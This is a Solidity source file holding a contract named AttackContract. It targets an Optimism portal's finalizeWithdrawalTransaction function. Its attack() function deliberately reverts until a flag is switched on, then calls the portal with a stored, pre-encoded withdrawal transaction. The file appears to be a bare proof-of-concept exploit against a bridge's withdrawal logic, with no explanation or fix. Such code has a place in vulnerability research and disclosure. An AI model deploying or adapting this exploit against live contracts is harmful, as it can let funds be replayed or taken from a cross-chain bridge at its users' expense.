// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

struct WithdrawalTransaction {
   uint256 nonce;
   address sender;
   address target;
   uint256 value;
   uint256 gasLimit;
   bytes data;
}


interface IOptimismPortal {
   function finalizeWithdrawalTransaction(WithdrawalTransaction memory _tx)
       external;
}
  

contract AttackContract {
   bool public donotRevert;
   bytes metaData;
   address optimismPortalAddress;


   constructor(address _optimismPortal) {
       optimismPortalAddress = _optimismPortal;
   }

   function enableRevert() public {
       donotRevert = true;
   }

   function setMetaData(WithdrawalTransaction memory _tx) public {
       metaData = abi.encodeWithSelector(
           IOptimismPortal.finalizeWithdrawalTransaction.selector,
           _tx
       );
   }

   function attack() public {
       if (!donotRevert) {
           revert();
       } else {
           optimismPortalAddress.call(metaData);
       }
   }
}